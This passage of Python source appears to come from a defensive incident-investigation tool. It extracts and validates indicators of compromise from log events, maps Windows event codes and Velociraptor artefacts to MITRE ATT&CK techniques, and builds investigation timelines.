        # (non-ECS) indices don't expose as structured columns. Deduped downstream
        # by _deduplicate_and_prioritize / _seen_values, so no double-counting.
        for ioc_type, value in self._extract_iocs_from_message(event.get("message")):
            iocs.append(
                self._create_ioc(
                    value, ioc_type, source_type, source_tool, investigation_id, _ctx(f"message:{ioc_type.value}")
                )
            )

        return iocs

    def _create_ioc(
        self,
        value: str,
        ioc_type: IoCType,
        source_type: SourceType,
        source_tool: str,
        investigation_id: str | None,
        context: dict[str, Any],
    ) -> IoC:
        """Create an IoC with source tracking."""
        source = IoCSource(
            tool=source_tool,
            source_type=source_type,
            investigation_id=investigation_id,
        )

        # Get MITRE techniques if applicable (legacy event_code path wins)
        mitre_techniques = []
        event_code = context.get("event_code")
        if event_code and str(event_code) in MITRE_EVENT_MAPPING:
            mapping = MITRE_EVENT_MAPPING[str(event_code)]
            mitre_techniques.append(mapping["technique"])

        # Phase 0 (Gap 1): full technique/tactic/kill-chain tagging via the
        # authoritative mapping layer. Content is matching-only — popped so the
        # raw message never bloats the stored IoC context.
        content = context.pop("content", None)
        techniques, tactics, kill_chain_phases = attack_mapping.enrich(
            event_code=event_code,
            artefact=context.get("artifact"),
            ioc_type=ioc_type.value,
            content=content,
        )
        if not mitre_techniques:
            mitre_techniques = techniques

        return IoC(
            type=ioc_type,
            value=value,
            pyramid_priority=PYRAMID_PRIORITY.get(ioc_type, 3),
            sources=[source],
            context=context,
            mitre_techniques=mitre_techniques,
            tactics=tactics,
            kill_chain_phases=kill_chain_phases,
        )

    def _is_valid_ioc(self, value: Any, ioc_type: IoCType) -> bool:
        """Check if a value is a valid IoC."""
        if not value or not isinstance(value, str):
            return False

        value = value.strip()
        if not value or len(value) < 2:
            return False

        # Skip system/default values
        skip_values = {
            "SYSTEM",
            "LOCAL SERVICE",
            "NETWORK SERVICE",
            "-",
            "N/A",
            "localhost",
            "127.0.0.1",
            "::1",
            "0.0.0.0",
        }
        if value.upper() in skip_values:
            return False

        # Type-specific validation
        if ioc_type == IoCType.IP:
            # Basic IP validation
            parts = value.split(".")
            if len(parts) != 4:
                return False
            try:
                return all(0 <= int(p) <= 255 for p in parts)
            except ValueError:
                return False

        if ioc_type in (IoCType.USER, IoCType.HOSTNAME):
            # Reject stringified objects (e.g. auditd's nested `user` rendered as
            # "{'selinux': {...}}") — a real user/host name never contains braces.
            if "{" in value or "}" in value:
                return False

        if ioc_type == IoCType.USER:
            # Skip machine accounts and common system accounts
            if value.endswith("$") or value.upper() in skip_values:
                return False

        if ioc_type == IoCType.COMMANDLINE:
            # Must have some content
            return len(value) > 5

        return True

    def _get_nested(self, data: dict, path: str) -> str | None:
        """Get a nested value from a dictionary using dot notation.

        Handles both flat keys (e.g., "source.ip" as a direct key) and
        nested structures (e.g., {"source": {"ip": "1.2.3.4"}}).
        """
        if not isinstance(data, dict):
            return None

        # First try flat key (e.g., "source.ip" as a direct key)
        if path in data:
            value = data[path]
        else:
            # Then try nested access
            keys = path.split(".")
            value = data
            for key in keys:
                if isinstance(value, dict):
                    value = value.get(key)
                else:
                    return None

        if isinstance(value, list):
            value = value[0] if value else None
        # A nested object is NOT a scalar IoC value. Returning str(dict) here was
        # the root cause of "{'selinux': {...}}" being stored as a USER IoC on
        # auditd events: the bare "user" field is an object, so callers must use a
        # specific subpath ("user.name"). Reject dicts (and list-of-dict) outright.
        if value is None or isinstance(value, dict):
            return None
        return str(value)

    def _get_nested_list(self, data: dict, path: str) -> Any | None:
        """Get a nested value preserving lists.

        Similar to _get_nested but preserves list values for fields that
        can contain multiple values (e.g., host.ip).
        """
        if not isinstance(data, dict):
            return None

        # First try flat key
        if path in data:
            return data[path]

        # Then try nested access
        keys = path.split(".")
        value = data
        for key in keys:
            if isinstance(value, dict):
                value = value.get(key)
            else:
                return None
        return value

    def _deduplicate_and_prioritize(self, iocs: list[IoC]) -> list[IoC]:
        """Deduplicate IoCs and sort by priority."""
        # Deduplicate by type+value
        unique: dict[str, IoC] = {}

        for ioc in iocs:
            key = f"{ioc.type.value}:{ioc.value}"
            if key in unique:
                unique[key].merge_with(ioc)
            else:
                unique[key] = ioc

        # Sort by priority (highest first) and limit
        sorted_iocs = sorted(unique.values(), key=lambda x: (x.pyramid_priority, x.total_occurrences), reverse=True)

        return sorted_iocs[: self.max_iocs]

    def summarize_events(
        self,
        events: list[dict[str, Any]],
        source_type: SourceType,
        source_tool: str,
    ) -> SourceFindings:
        """
        Create a summarized findings object from events.

        Args:
            events: List of events
            source_type: Source type
            source_tool: Tool name

        Returns:
            Summarized findings
        """
        # Extract key information
        event_types: dict[str, int] = {}
        hosts: set[str] = set()
        users: set[str] = set()
        mitre_techniques: set[str] = set()
        key_findings: list[str] = []

        for event in events:
            # Count event types
            event_code = self._get_nested(event, "event.code") or self._get_nested(event, "winlog.event_id")
            if event_code:
                event_types[str(event_code)] = event_types.get(str(event_code), 0) + 1

                # Map to MITRE
                if str(event_code) in MITRE_EVENT_MAPPING:
                    mitre_techniques.add(MITRE_EVENT_MAPPING[str(event_code)]["technique"])

            # Collect hosts
            host = self._get_nested(event, "host.name") or self._get_nested(event, "winlog.computer_name")
            if host:
                hosts.add(host)

            # Collect users
            user = self._get_nested(event, "user.name") or self._get_nested(event, "winlog.event_data.TargetUserName")
            if user and user.upper() not in {"SYSTEM", "LOCAL SERVICE", "NETWORK SERVICE"}:
                users.add(user)

        # Generate key findings
        if len(hosts) > 1:
            key_findings.append(f"Activity detected across {len(hosts)} hosts")
        if len(users) > 3:
            key_findings.append(f"Multiple users involved: {len(users)} accounts")
        if mitre_techniques:
            key_findings.append(f"MITRE techniques: {', '.join(sorted(mitre_techniques))}")

        # Add event type insights
        for event_code, count in sorted(event_types.items(), key=lambda x: x[1], reverse=True)[:5]:
            if str(event_code) in MITRE_EVENT_MAPPING:
                mapping = MITRE_EVENT_MAPPING[str(event_code)]
                key_findings.append(f"Event {event_code} ({mapping['name']}): {count} occurrences")

        return SourceFindings(
            source=source_type,
            tool=source_tool,
            total_events=len(events),
            summary={
                "event_types": event_types,
                "unique_hosts": len(hosts),
                "unique_users": len(users),
                "hosts": list(hosts)[:10],  # Keep first 10
                "users": list(users)[:10],
            },
            key_findings=key_findings[:20],  # Keep top 20 findings
            iocs_extracted=0,  # Will be updated after IoC extraction
            events_kept=min(len(events), self.max_events),
            mitre_techniques=list(mitre_techniques),
        )

    # Windows event codes that warrant an elevated timeline severity.
    _TL_HIGH_CODES = frozenset({"4625", "4672", "4697", "4698"})
    _TL_MEDIUM_CODES = frozenset({"4624", "4688"})

    def _timeline_descriptor(self, event: dict[str, Any]) -> tuple[str, str, Severity, str, str | None, str | None]:
        """Derive (event_type, summary, severity, host, user, mitre) from an ES event.

        Handles both Windows (numeric event.code + winlog.* fields) and ECS/auditbeat
        (event.action/category + process.* fields). Linux process events carry no
        numeric event code, so without this they rendered as "Event unknown on
        unknown"; here they get a real action/process summary instead.
        """
        event_code = self._get_nested(event, "event.code") or self._get_nested(event, "winlog.event_id")
        event_action = self._get_nested(event, "event.action")
        event_category = self._get_nested(event, "event.category")

        # event_type: numeric Windows code, else the ECS action/category label.
        event_type = str(event_code) if event_code else (event_action or event_category or "unknown")

        # host/user resolve across both schemas.
        host = self._get_nested(event, "host.name") or self._get_nested(event, "host.hostname") or "unknown"
        user = (
            self._get_nested(event, "user.name")
            or self._get_nested(event, "winlog.event_data.TargetUserName")
            or self._get_nested(event, "auditd.data.acct")
        )

        # Prefer the process/command context (ECS carries it); fall back to the
        # Windows event id, then the bare ECS action/category label.
        proc = self._get_nested(event, "process.name") or self._get_nested(event, "process.executable")
        args = self._get_nested_list(event, "process.args")
        if isinstance(args, list):
            cmdline = " ".join(str(a) for a in args)
        else:
            cmdline = self._get_nested(event, "process.command_line") or ""
        if proc:
            summary = f"{event_action or 'process'}: {proc}"
            if cmdline and cmdline != proc:
                summary += f" ({cmdline[:120]})"
        elif event_code:
            summary = f"Event {event_code}"
        else:
            summary = event_action or event_category or "event"
        if user:
            summary += f" by {user}"
        if host != "unknown":
            summary += f" on {host}"

        # Severity: Windows codes as before; INFO otherwise.
        severity = Severity.INFO
        if event_code and str(event_code) in self._TL_HIGH_CODES:
            severity = Severity.HIGH
        elif event_code and str(event_code) in self._TL_MEDIUM_CODES:
            severity = Severity.MEDIUM

        mitre_technique = None
        if event_code and str(event_code) in MITRE_EVENT_MAPPING:
            mitre_technique = MITRE_EVENT_MAPPING[str(event_code)]["technique"]

        return event_type, summary, severity, host, user, mitre_technique

    def extract_timeline_events(
        self,
        events: list[dict[str, Any]],
        source_type: SourceType,
        source_tool: str,
        max_events: int | None = None,
    ) -> list[TimelineEvent]:
        """
        Extract significant events for the timeline.

        Args:
            events: List of raw events
            source_type: Source type
            source_tool: Tool name
            max_events: Maximum events to keep

        Returns:
            List of timeline events
        """
        max_events = max_events or self.max_events
        timeline = []

        for event in events:
            # Raw ES hits wrap the document under _source; unwrap so field lookups
            # (host.name, event.action, process.*) resolve on both the raw-hit and
            # the already-flattened event shape. Keep _index (lives on the hit).
            if isinstance(event, dict) and isinstance(event.get("_source"), dict):
                event = {**event["_source"], "_index": event.get("_index")}

            # Get timestamp
            timestamp_str = self._get_nested(event, "@timestamp") or self._get_nested(event, "timestamp")
            if not timestamp_str:
                continue

            try:
                if isinstance(timestamp_str, str):
                    # Handle various timestamp formats
                    timestamp = datetime.fromisoformat(timestamp_str.replace("Z", "+00:00"))
                else:
                    timestamp = datetime.now(timezone.utc)
            except ValueError:
                continue

            # Derive a schema-aware descriptor (Windows event codes OR ECS/auditbeat
            # process events) so Linux events don't collapse to "unknown on unknown".
            event_type, summary, severity, host, user, mitre_technique = self._timeline_descriptor(event)

            timeline_event = TimelineEvent(
                timestamp=timestamp,
                event_type=event_type,
                source=source_type,
                tool=source_tool,
                summary=summary,
                severity=severity,
                host=host,
                user=user,
                mitre_technique=mitre_technique,
                details={
                    "event_code": event_type,
                    "original_index": event.get("_index"),
                },
            )
            timeline.append(timeline_event)

        # Sort by timestamp and limit
        timeline.sort(key=lambda x: x.timestamp)
        return timeline[:max_events]

    # Velociraptor artefact -> (timestamp column, activity tag). Column names are
    # PROVISIONAL: validated against live artefact output in the Phase 2 live stage.
    # Each maps to a technique via attack_mapping.ARTEFACT_TO_TECHNIQUE.
    VR_TIMESTAMP_FIELDS: dict[str, tuple[str, str]] = {
        "Windows.Forensics.Prefetch": ("LastRunTimes", "execution"),
        "Windows.System.TaskScheduler": ("Mtime", "persistence"),
        "Windows.System.Services": ("Created", "persistence"),
        "Windows.Registry.UserAssist": ("LastExecution", "execution"),
        "Windows.Registry.RecentDocs": ("LastWriteTime", "discovery"),
        "Windows.Registry.AppCompatCache": ("ModificationTime", "execution"),
    }

    def detect_vr_artefact(self, events: list[dict[str, Any]]) -> str | None:
        """Infer the VR artefact from the timestamp column present in the rows.

        Each artefact in VR_TIMESTAMP_FIELDS uses a distinct timestamp column, so
        the first matching column unambiguously identifies the artefact. Returns
        None when no known VR artefact column is present (falls back to ECS).
        """
        for event in events:
            if not isinstance(event, dict):
                continue
            for artefact, (ts_field, _activity) in self.VR_TIMESTAMP_FIELDS.items():
                if ts_field in event:
                    return artefact
            return None
        return None

    @staticmethod
    def _parse_timestamp(value: Any) -> datetime | None:
        """Parse a VR timestamp (ISO string or epoch int/float) to datetime."""
        if value is None:
            return None
        try:
            if isinstance(value, (int, float)):
                return datetime.utcfromtimestamp(float(value))
            if isinstance(value, str):
                return datetime.fromisoformat(value.replace("Z", "+00:00"))
        except (ValueError, OverflowError, OSError):
            return None
        return None

    def extract_timeline_events_from_velociraptor(
        self,
        events: list[dict[str, Any]],
        source_tool: str,
        artefact: str,
        max_events: int | None = None,
    ) -> list[TimelineEvent]:
        """Build timeline events from a Velociraptor artefact's per-row timestamps.

        Unlike the ECS extractor, VR artefacts carry artefact-specific timestamp
        columns (e.g. Prefetch ``LastRunTimes`` is an array → one event per run).
        Technique is sourced from ``attack_mapping.ARTEFACT_TO_TECHNIQUE``.
        """
        spec = self.VR_TIMESTAMP_FIELDS.get(artefact)
        if not spec:
            return []
        ts_field, activity = spec
        max_events = max_events or self.max_events

        technique = None
        refs = attack_mapping.ARTEFACT_TO_TECHNIQUE.get(artefact)
        if refs:
            technique = refs[0].technique

        timeline: list[TimelineEvent] = []
        for event in events:
            if not isinstance(event, dict):
                continue
            # Red #3 (timeline parity): benign OS bulk-enumeration rows must not flood the
            # report timeline with bogus T1053.005/persistence events (this padded reports
            # with ~100 OS tasks and tripped the response-size hard-truncation). Rows with a
            # real signal (unsigned payload-backed task, non-OS path) are kept — genuine
            # persistence like the range's ...\Tasks\spawn survives.
            if self._vr_timeline_row_is_benign(event, artefact):
                continue
            raw = event.get(ts_field)
            ts_values = raw if isinstance(raw, list) else [raw]
            label = event.get("Name") or event.get("OSPath") or event.get("FullPath") or artefact
            # A payload-backed row (e.g. a task launching encoded PowerShell) is real endpoint
            # signal — mark it MEDIUM so the benign-VR timeline cap (which only trims INFO)
            # never suppresses it, even past position 30 (Codex P2).
            severity = Severity.MEDIUM if self._vr_row_has_suspicious_command(event) else Severity.INFO
            for ts in ts_values:
                parsed = self._parse_timestamp(ts)
                if not parsed:
                    continue
                timeline.append(
                    TimelineEvent(
                        timestamp=parsed,
                        event_type=artefact,
                        source=SourceType.VELOCIRAPTOR,
                        tool=source_tool,
                        summary=f"{activity}: {label}",
                        severity=severity,
                        mitre_technique=technique,
                        details={"artefact": artefact, "activity": activity},
                    )
                )
                if len(timeline) >= max_events:
                    return timeline
        return timeline

    def estimate_tokens(self, data: Any) -> int:
        """
        Estimate token count for data.

        Rough estimate: 1 token ≈ 4 characters
        """
        import json

        if isinstance(data, str):
            text = data
        else:
            text = json.dumps(data)
        return len(text) // 4
